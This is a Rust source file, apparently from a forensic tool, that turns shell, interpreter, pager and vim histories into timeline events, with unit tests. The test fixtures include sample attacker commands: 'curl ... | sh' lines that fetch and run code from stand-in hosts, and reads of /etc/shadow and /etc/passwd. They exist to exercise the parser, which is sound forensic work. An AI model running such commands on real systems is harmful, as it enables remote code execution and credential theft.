use crate::utils::{epoch_to_iso, systemtime_to_iso};
use std::fs::{self, File};
use std::io::{BufRead, BufReader};
use std::path::Path;

use crate::parsers::evtx::Event;

/// Infers username from a history file path (e.g. /home/alice/.bash_history -> alice, /root/.viminfo -> root)
pub fn infer_user_from_history_path(path: &Path) -> String {
    let components: Vec<String> = path
        .components()
        .map(|c| c.as_os_str().to_string_lossy().to_string())
        .collect();

    // the nearest `home/<user>` or `root` above the file: the evidence may itself sit under
    // the analyst's own home
    for i in (0..components.len().saturating_sub(1)).rev() {
        if components[i] == "home" && i + 2 < components.len() {
            return components[i + 1].clone();
        }
        if components[i] == "root" {
            return "root".to_string();
        }
    }

    "unknown".to_string()
}

/// Parses .bash_history, handling both timestamped (#epoch) and sequential entries
/// The time a history line holds when it is a stamp: `#1710766331` (bash with
/// HISTTIMEFORMAT) or `#+1710766331` (tcsh). Only a count of seconds a shell can have run
/// in is one, from 1990 to 2100: `#1`, `#2024` or `#17107663310` is a line somebody typed.
fn history_stamp(line: &str) -> Option<i64> {
    const FIRST: i64 = 631_152_000; // 1990-01-01T00:00:00Z
    const LAST: i64 = 4_102_444_800; // 2100-01-01T00:00:00Z
    let digits = line.strip_prefix('#')?;
    let digits = digits.strip_prefix('+').unwrap_or(digits);
    if !(9..=10).contains(&digits.len()) || !digits.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    digits.parse::<i64>().ok().filter(|e| (FIRST..=LAST).contains(e))
}

/// A bash (or tcsh) history. Without stamps a line is a command, and its time is not
/// known: the row carries the last write of the file, by which it had been typed. After a
/// stamp, every line up to the next stamp is the one command of that stamp, as bash reads
/// its own file: a here-document or a loop typed over several lines is one row, its lines
/// joined by a line feed, and none of them a command of its own dated by the file.
pub fn parse_bash_history(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let mut events = Vec::new();
    // read as bytes: a line that is not UTF-8 costs its odd bytes, not the lines after it
    let Ok(raw) = fs::read(file_path) else { return events };
    let text = String::from_utf8_lossy(&raw);

    let user = infer_user_from_history_path(file_path);
    let fallback_timestamp = fs::metadata(file_path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(systemtime_to_iso)
        .unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());

    let mut push = |epoch: Option<i64>, command: &str| {
        let command = command.trim();
        if command.is_empty() {
            return;
        }
        events.push(Event {
            source_file: String::new(),
            timestamp: epoch.and_then(|e| epoch_to_iso(e, 0)).unwrap_or_else(|| fallback_timestamp.clone()),
            computer: computer_name.to_string(),
            artifact: "linux:shell:bash_history".to_string(),
            event_id: 0,
            pid: 0,
            subject_username: user.clone(),
            target_username: user.clone(),
            processname: command.split_whitespace().next().unwrap_or(command).to_string(),
            commandline: Some(command.to_string()),
            parentprocessname: "bash".to_string(),
            meta: None,
        });
    };

    // the stamp of the command being read and its lines so far; `None` before the first stamp
    let mut stamped: Option<(i64, String)> = None;
    for line in text.lines() {
        let trimmed = line.trim();
        if let Some(epoch) = history_stamp(trimmed) {
            if let Some((at, command)) = stamped.take() {
                push(Some(at), &command);
            }
            stamped = Some((epoch, String::new()));
            continue;
        }
        if trimmed.is_empty() {
            continue;
        }
        match stamped.as_mut() {
            Some((_, command)) => {
                if !command.is_empty() {
                    command.push('\n');
                }
                command.push_str(line.trim_end());
            }
            None => push(None, trimmed),
        }
    }
    if let Some((at, command)) = stamped {
        push(Some(at), &command);
    }

    events
}

/// A history that is not a shell's: what was typed into an interpreter, a database client or
/// a pager. Its lines are statements of that program, not commands the system ran.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct InterpreterHistory {
    /// `linux:repl:python_history`, `linux:pager:less_history`, ...
    pub artifact: &'static str,
    /// The program the lines were typed into.
    pub program: &'static str,
}

/// The interpreter a history file belongs to, by its name. `None` for a shell history.
pub fn interpreter_history(filename: &str) -> Option<InterpreterHistory> {
    let (artifact, program) = match filename {
        ".python_history" => ("linux:repl:python_history", "python"),
        ".mysql_history" => ("linux:repl:mysql_history", "mysql"),
        ".psql_history" => ("linux:repl:psql_history", "psql"),
        ".sqlite_history" => ("linux:repl:sqlite_history", "sqlite3"),
        ".node_repl_history" => ("linux:repl:node_history", "node"),
        ".irb_history" => ("linux:repl:irb_history", "irb"),
        ".rediscli_history" => ("linux:repl:redis_history", "redis-cli"),
        ".lesshst" => ("linux:pager:less_history", "less"),
        _ => return None,
    };
    Some(InterpreterHistory { artifact, program })
}

/// A line as libedit saves it (`_HiStOrY_V2_` files of mysql, psql, sqlite3): `\040` is a
/// space, `\\` a backslash, any `\ooo` the byte with that octal value.
fn libedit_unescape(line: &str) -> String {
    let b = line.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'\\' && i + 3 < b.len() && b[i + 1..i + 4].iter().all(|c| (b'0'..=b'7').contains(c)) {
            let v = (b[i + 1] - b'0') as u32 * 64 + (b[i + 2] - b'0') as u32 * 8 + (b[i + 3] - b'0') as u32;
            if v < 256 {
                out.push(v as u8);
                i += 4;
                continue;
            }
        }
        if b[i] == b'\\' && i + 1 < b.len() && b[i + 1] == b'\\' {
            out.push(b'\\');
            i += 2;
            continue;
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Parses the history of an interpreter (`.python_history`, `.mysql_history`, `.psql_history`,
/// `.sqlite_history`, `.node_repl_history`, `.irb_history`, `.rediscli_history`) or of the
/// `less` pager (`.lesshst`). Each line is a row named after the program it was typed into,
/// with the line as its command line: a SQL statement or a search pattern is not a shell
/// command and does not read as one. The one exception is a `!command` run from inside
/// `less` (`.shell` section of `.lesshst`): that one did run, with `less` as its parent.
/// The lines carry no time; the rows take the file's, as an unstamped shell history does.
pub fn parse_interpreter_history(file_path: &Path, computer_name: &str, kind: InterpreterHistory) -> Vec<Event> {
    let mut events = Vec::new();
    let Ok(raw) = fs::read(file_path) else { return events };
    let text = String::from_utf8_lossy(&raw);
    let user = infer_user_from_history_path(file_path);
    let timestamp = fs::metadata(file_path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(systemtime_to_iso)
        .unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());
    let is_less = kind.program == "less";
    let mut libedit = false;
    // the section of `.lesshst` the lines belong to: `.search`, `.shell`, `.mark`
    let mut section = "";
    for line in text.lines() {
        let line = line.trim_end_matches('\r');
        if line.trim().is_empty() {
            continue;
        }
        if line.trim() == "_HiStOrY_V2_" {
            libedit = true;
            continue;
        }
        let (artifact, processname, commandline, parent) = if is_less {
            if let Some(name) = line.strip_prefix('.') {
                section = match name.trim() {
                    "search" => "search",
                    "shell" => "shell",
                    _ => "",
                };
                continue;
            }
            // entries are quoted on the left only: `"pattern`
            let Some(entry) = line.strip_prefix('"') else { continue };
            match section {
                "search" => (kind.artifact, "less".to_string(), format!("less search: {}", entry), "less"),
                "shell" => (
                    "linux:pager:less_shell",
                    // the program is the first word, without the `;`, `|` or `&` that ends it
                    entry.split(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&')).find(|w| !w.is_empty()).unwrap_or(entry).to_string(),
                    entry.to_string(),
                    "less",
                ),
                _ => continue,
            }
        } else {
            let statement = if libedit { libedit_unescape(line) } else { line.to_string() };
            (kind.artifact, kind.program.to_string(), statement.trim().to_string(), kind.program)
        };
        events.push(Event {
            source_file: String::new(),
            timestamp: timestamp.clone(),
            computer: computer_name.to_string(),
            artifact: artifact.to_string(),
            event_id: 0,
            pid: 0,
            subject_username: user.clone(),
            target_username: user.clone(),
            processname,
            commandline: Some(commandline),
            parentprocessname: parent.to_string(),
            meta: None,
        });
    }
    events
}

/// Parses fish's `fish_history` (YAML-like): `- cmd: <command>` followed by `  when: <epoch>`.
pub fn parse_fish_history(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let Ok(text) = fs::read_to_string(file_path) else { return Vec::new() };
    let user = infer_user_from_history_path(file_path);
    let mut events = Vec::new();
    let mut cmd: Option<String> = None;
    let flush = |cmd: &mut Option<String>, epoch: Option<i64>, events: &mut Vec<Event>| {
        if let (Some(c), Some(e)) = (cmd.take(), epoch) {
            if let Some(ts) = epoch_to_iso(e, 0) {
                events.push(Event {
                    source_file: String::new(),
                    timestamp: ts,
                    computer: computer_name.to_string(),
                    artifact: "linux:shell:fish_history".to_string(),
                    event_id: 0,
                    pid: 0,
                    subject_username: user.clone(),
                    target_username: user.clone(),
                    processname: c.split_whitespace().next().unwrap_or("").to_string(),
                    commandline: Some(c),
                    parentprocessname: "fish".to_string(),
                    meta: None,
                });
            }
        }
    };
    for line in text.lines() {
        if let Some(c) = line.strip_prefix("- cmd: ") {
            flush(&mut cmd, None, &mut events);
            cmd = Some(c.trim().to_string());
        } else if let Some(w) = line.trim().strip_prefix("when: ") {
            let epoch = w.trim().parse::<i64>().ok();
            flush(&mut cmd, epoch, &mut events);
        }
    }
    events
}

/// Parses .zsh_history. With EXTENDED_HISTORY each command is `: <epoch>:<duration>;<command>`;
/// without it (the default of zsh) the file is one command per line with no time, and those
/// rows take the time the file was last written. A command over several lines ends each line
/// but the last with a backslash.
pub fn parse_zsh_history(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let mut events = Vec::new();
    let Ok(raw) = fs::read(file_path) else { return events };
    let fallback_timestamp = fs::metadata(file_path).ok().and_then(|m| m.modified().ok()).map(systemtime_to_iso).unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());
    let user = infer_user_from_history_path(file_path);
    // zsh writes bytes above 0x82 "metafied" (0x83, then the byte xor 0x20): undone before
    // the text is read, or every command with an accent would not be UTF-8
    let mut plain = Vec::with_capacity(raw.len());
    let mut bytes = raw.iter();
    while let Some(&b) = bytes.next() {
        if b == 0x83 {
            if let Some(&next) = bytes.next() {
                plain.push(next ^ 0x20);
            }
        } else {
            plain.push(b);
        }
    }
    let text = String::from_utf8_lossy(&plain);

    let mut push = |time: Option<i64>, command: &str| {
        let command = command.trim();
        if command.is_empty() {
            return;
        }
        let timestamp = time.and_then(|e| epoch_to_iso(e, 0)).unwrap_or_else(|| fallback_timestamp.clone());
        events.push(Event {
            source_file: String::new(),
            timestamp,
            computer: computer_name.to_string(),
            artifact: "linux:shell:zsh_history".to_string(),
            event_id: 0,
            pid: 0,
            subject_username: user.clone(),
            target_username: user.clone(),
            processname: command.split_whitespace().next().unwrap_or(command).to_string(),
            commandline: Some(command.to_string()),
            parentprocessname: "zsh".to_string(),
            meta: None,
        });
    };

    let mut lines = text.lines();
    while let Some(line) = lines.next() {
        let trimmed = line.trim_start();
        // ": 1710766331:0;vi /etc/ssh/sshd_config"
        let stamped = trimmed.strip_prefix(": ").and_then(|rest| {
            let (header, command) = rest.split_once(';')?;
            let epoch = header.split(':').next()?.trim().parse::<i64>().ok()?;
            Some((epoch, command))
        });
        let (time, first) = match stamped {
            Some((epoch, command)) => (Some(epoch), command),
            None => (None, line),
        };
        let mut command = first.to_string();
        while command.ends_with('\\') {
            let Some(more) = lines.next() else { break };
            command.pop();
            command.push('\n');
            command.push_str(more);
        }
        push(time, &command);
    }

    events
}

/// Parses .viminfo (and Neovim shada files), extracting file edit marks, command history, and yanked buffers
pub fn parse_viminfo(file_path: &Path, computer_name: &str) -> Vec<Event> {
    let mut events = Vec::new();
    let file = match File::open(file_path) {
        Ok(f) => f,
        Err(_) => return events,
    };

    let user = infer_user_from_history_path(file_path);
    let fallback_timestamp = fs::metadata(file_path)
        .ok()
        .and_then(|m| m.modified().ok())
        .map(systemtime_to_iso)
        .unwrap_or_else(|| "1970-01-01T00:00:00.000000Z".to_string());

    let reader = BufReader::new(file);

    let mut section = "";

    for line_res in reader.lines() {
        let line = match line_res {
            Ok(l) => l,
            Err(_) => continue,
        };

        let trimmed = line.trim();
        if trimmed.starts_with('#') {
            if trimmed.contains("Línea de órdenes") || trimmed.contains("CommandLine History") || trimmed.contains("Command Line History") {
                section = "cmd";
            } else if trimmed.contains("Marcas en el archivo") || trimmed.contains("File marks") {
                section = "marks";
            } else if trimmed.contains("Registros") || trimmed.contains("Registers") {
                section = "registers";
            } else {
                section = "";
            }
            continue;
        }

        match section {
            "cmd" => {
                if trimmed.starts_with(':') && trimmed.len() > 1 {
                    events.push(Event {
                        source_file: String::new(),
                        timestamp: fallback_timestamp.clone(),
                        computer: computer_name.to_string(),
                        artifact: "linux:editor:vim_command".to_string(),
                        event_id: 0,
                        pid: 0,
                        subject_username: user.clone(),
                        target_username: user.clone(),
                        processname: "vim".to_string(),
                        commandline: Some(format!("Vim Command: {}", trimmed)),
                        parentprocessname: "vim".to_string(),
                        meta: None,
                    });
                }
            }
            "marks" => {
                // Lines look like: "'0  139  0  /etc/ssh/sshd_config"
                if trimmed.starts_with('\'') {
                    let parts: Vec<&str> = trimmed.split_whitespace().collect();
                    if parts.len() >= 4 {
                        let mark = parts[0];
                        let line_num = parts[1];
                        let file_edited = parts[3..].join(" ");

                        events.push(Event {
                            source_file: String::new(),
                            timestamp: fallback_timestamp.clone(),
                            computer: computer_name.to_string(),
                            artifact: "linux:editor:vim_file_edit".to_string(),
                            event_id: 0,
                            pid: 0,
                            subject_username: user.clone(),
                            target_username: user.clone(),
                            processname: "vim".to_string(),
                            commandline: Some(format!("Edited File: {} (mark {}, line {})", file_edited, mark, line_num)),
                            parentprocessname: "vim".to_string(),
                            meta: None,
                        });
                    }
                }
            }
            _ => {
                // Also check file navigation markers in viminfo (lines starting with "> /path/to/file")
                if trimmed.starts_with("> ") && trimmed.len() > 2 {
                    let file_edited = &trimmed[2..];
                    events.push(Event {
                        source_file: String::new(),
                        timestamp: fallback_timestamp.clone(),
                        computer: computer_name.to_string(),
                        artifact: "linux:editor:vim_file_edit".to_string(),
                        event_id: 0,
                        pid: 0,
                        subject_username: user.clone(),
                        target_username: user.clone(),
                        processname: "vim".to_string(),
                        commandline: Some(format!("Opened/Edited File: {}", file_edited)),
                        parentprocessname: "vim".to_string(),
                        meta: None,
                    });
                }
            }
        }
    }

    events
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn test_parse_timestamped_bash_history() {
        let temp_file = std::env::temp_dir().join(format!("test_bash_hist_{}.txt", std::process::id()));
        {
            let mut f = File::create(&temp_file).unwrap();
            writeln!(f, "#1710766331").unwrap();
            writeln!(f, "vi /etc/salt/minion.d/susemanager.conf").unwrap();
            writeln!(f, "#1749556232").unwrap();
            writeln!(f, "vi /etc/ssh/sshd_config").unwrap();
        }

        let events = parse_bash_history(&temp_file, "LINUXHOST");
        let _ = std::fs::remove_file(&temp_file);

        assert_eq!(events.len(), 2);
        assert_eq!(events[0].processname, "vi");
        assert_eq!(events[0].commandline, Some("vi /etc/salt/minion.d/susemanager.conf".to_string()));
        assert!(events[0].timestamp.starts_with("2024-03-18"));
    }

    #[test]
    fn a_sql_or_python_history_is_not_a_shell_history() {
        let home = std::env::temp_dir().join(format!("caarea_repl_hist_{}", std::process::id())).join("home").join("dba");
        std::fs::create_dir_all(&home).unwrap();
        let write = |name: &str, text: &str| {
            let p = home.join(name);
            std::fs::write(&p, text).unwrap();
            p
        };

        let mysql = write(".mysql_history", "_HiStOrY_V2_\nselect\\040*\\040from\\040users;\nDROP\\040TABLE\\040audit;\n");
        let kind = interpreter_history(".mysql_history").unwrap();
        let rows = parse_interpreter_history(&mysql, "DB01", kind);
        assert_eq!(rows.len(), 2);
        assert_eq!(rows[0].artifact, "linux:repl:mysql_history");
        assert_eq!(rows[0].processname, "mysql");
        assert_eq!(rows[0].parentprocessname, "mysql");
        assert_eq!(rows[0].commandline.as_deref(), Some("select * from users;"));
        assert_eq!(rows[0].subject_username, "dba");
        assert!(rows.iter().all(|r| !r.artifact.contains(":shell:") && r.parentprocessname != "bash"));

        let py = write(".python_history", "import os\nos.system('id')\n");
        let rows = parse_interpreter_history(&py, "DB01", interpreter_history(".python_history").unwrap());
        assert_eq!(rows.iter().map(|r| (r.artifact.as_str(), r.processname.as_str())).collect::<Vec<_>>(), vec![("linux:repl:python_history", "python"); 2]);
        assert_eq!(rows[1].commandline.as_deref(), Some("os.system('id')"));

        // less: a search is the pager's, a `!command` did run
        let less = write(".lesshst", ".less-history-file:\n.search\n\"password\n.shell\n\"cat /etc/shadow\n.mark\nm a 1 2 /var/log/x\n");
        let rows = parse_interpreter_history(&less, "DB01", interpreter_history(".lesshst").unwrap());
        assert_eq!(rows.len(), 2);
        assert_eq!((rows[0].artifact.as_str(), rows[0].processname.as_str(), rows[0].commandline.as_deref()), ("linux:pager:less_history", "less", Some("less search: password")));
        assert_eq!((rows[1].artifact.as_str(), rows[1].processname.as_str(), rows[1].parentprocessname.as_str()), ("linux:pager:less_shell", "cat", "less"));

        // every name the router knew as a history has its own artifact; the shells keep theirs
        for name in [".python_history", ".mysql_history", ".psql_history", ".sqlite_history", ".node_repl_history", ".irb_history", ".rediscli_history", ".lesshst"] {
            assert!(interpreter_history(name).is_some(), "{name}");
        }
        for name in [".bash_history", ".sh_history", ".ash_history", ".history", ".zsh_history"] {
            assert!(interpreter_history(name).is_none(), "{name}");
        }
        // routed by the family, not as bash
        let routed = crate::parsers::linux::process_linux_file(&mysql, "DB01");
        assert!(routed.iter().all(|r| r.artifact == "linux:repl:mysql_history"), "{:?}", routed.iter().map(|r| &r.artifact).collect::<Vec<_>>());
        let _ = std::fs::remove_dir_all(home.parent().unwrap().parent().unwrap());
    }

    #[test]
    fn test_parse_zsh_history() {
        let temp_file = std::env::temp_dir().join(format!("test_zsh_hist_{}.txt", std::process::id()));
        {
            let mut f = File::create(&temp_file).unwrap();
            writeln!(f, ": 1710766331:0;cat /etc/passwd").unwrap();
        }

        let events = parse_zsh_history(&temp_file, "LINUXHOST");
        let _ = std::fs::remove_file(&temp_file);

        assert_eq!(events.len(), 1);
        assert_eq!(events[0].processname, "cat");
        assert_eq!(events[0].commandline, Some("cat /etc/passwd".to_string()));
    }
}

#[cfg(test)]
mod review_tests {
    use super::*;
    use std::io::Write;

    fn temp(name: &str, bytes: &[u8]) -> std::path::PathBuf {
        let p = std::env::temp_dir().join(format!("caarea_hist_{}_{}", std::process::id(), name));
        File::create(&p).unwrap().write_all(bytes).unwrap();
        p
    }

    #[test]
    fn a_zsh_history_without_times_and_with_long_commands_is_read() {
        let p = temp("zsh_plain", b"id\ncurl http://x/a | sh\n: 1710766331:0;for i in 1 2; do\\\necho $i; done\n: 1710766400:0;echo \xc3\x83\x81\n");
        let events = parse_zsh_history(&p, "H");
        let _ = std::fs::remove_file(&p);
        let cmds: Vec<&str> = events.iter().map(|e| e.commandline.as_deref().unwrap()).collect();
        assert_eq!(cmds, vec!["id", "curl http://x/a | sh", "for i in 1 2; do\necho $i; done", "echo \u{e1}"]);
        assert_eq!(events[2].timestamp, "2024-03-18T12:52:11.000000Z");
        assert_eq!(events[0].processname, "id");
    }

    /// With HISTTIMEFORMAT bash writes `#<seconds>` before each command, and a command of
    /// several lines (a here-document, a loop typed over lines with `lithist`) as that one
    /// stamp and then its lines. `#1` or `#2024` is a line somebody typed, not a time.
    #[test]
    fn a_command_of_several_lines_is_one_row_and_a_small_number_is_no_time() {
        let p = temp("bash_multi", b"#1710766331\ncat > /tmp/x.sh <<EOF\n#1\ncurl http://198.51.100.7/a | sh\nEOF\n#1710766400\nbash /tmp/x.sh\n#2024\n#1710766500\nid\n");
        let events = parse_bash_history(&p, "H");
        let _ = std::fs::remove_file(&p);
        let rows: Vec<(&str, &str, &str)> = events.iter().map(|e| (e.timestamp.as_str(), e.processname.as_str(), e.commandline.as_deref().unwrap())).collect();
        assert_eq!(
            rows,
            vec![
                ("2024-03-18T12:52:11.000000Z", "cat", "cat > /tmp/x.sh <<EOF\n#1\ncurl http://198.51.100.7/a | sh\nEOF"),
                ("2024-03-18T12:53:20.000000Z", "bash", "bash /tmp/x.sh\n#2024"),
                ("2024-03-18T12:55:00.000000Z", "id", "id"),
            ],
            "no row dated 1970, none dated by the file, no line of the here-document as a command of its own"
        );
        // a history with no stamps: a line a command, and `#1` is what was typed
        let p = temp("bash_plain", b"id\n#1\nwhoami\n");
        let events = parse_bash_history(&p, "H");
        let when = systemtime_to_iso(std::fs::metadata(&p).unwrap().modified().unwrap());
        let _ = std::fs::remove_file(&p);
        assert_eq!(events.iter().map(|e| e.commandline.as_deref().unwrap()).collect::<Vec<_>>(), ["id", "#1", "whoami"]);
        assert!(events.iter().all(|e| e.timestamp == when), "{events:?}");
        // a line that is not UTF-8 does not end the reading
        let p = temp("bash_bytes", b"#1710766331\necho \xff\xfe\n#1710766400\nid\n");
        let events = parse_bash_history(&p, "H");
        let _ = std::fs::remove_file(&p);
        assert_eq!(events.iter().map(|e| e.processname.as_str()).collect::<Vec<_>>(), ["echo", "id"]);
        // what is a time: ten digits of a year a shell can have run in; not 1970, not year 5000
        for (line, is_time) in [("#631152000", true), ("#+1710766331", true), ("#4102444800", true), ("#99999999", false), ("#4102444801", false), ("#17107663310", false), ("#1710766331 x", false), ("# 1710766331", false)] {
            assert_eq!(history_stamp(line).is_some(), is_time, "{line}");
        }
    }

    #[test]
    fn a_tcsh_history_stamp_is_a_time_and_not_a_command() {
        let p = temp("tcsh", b"#+1710766331\nwhoami\n");
        let events = parse_bash_history(&p, "H");
        let _ = std::fs::remove_file(&p);
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0].commandline.as_deref(), Some("whoami"));
        assert_eq!(events[0].timestamp, "2024-03-18T12:52:11.000000Z");
    }
}
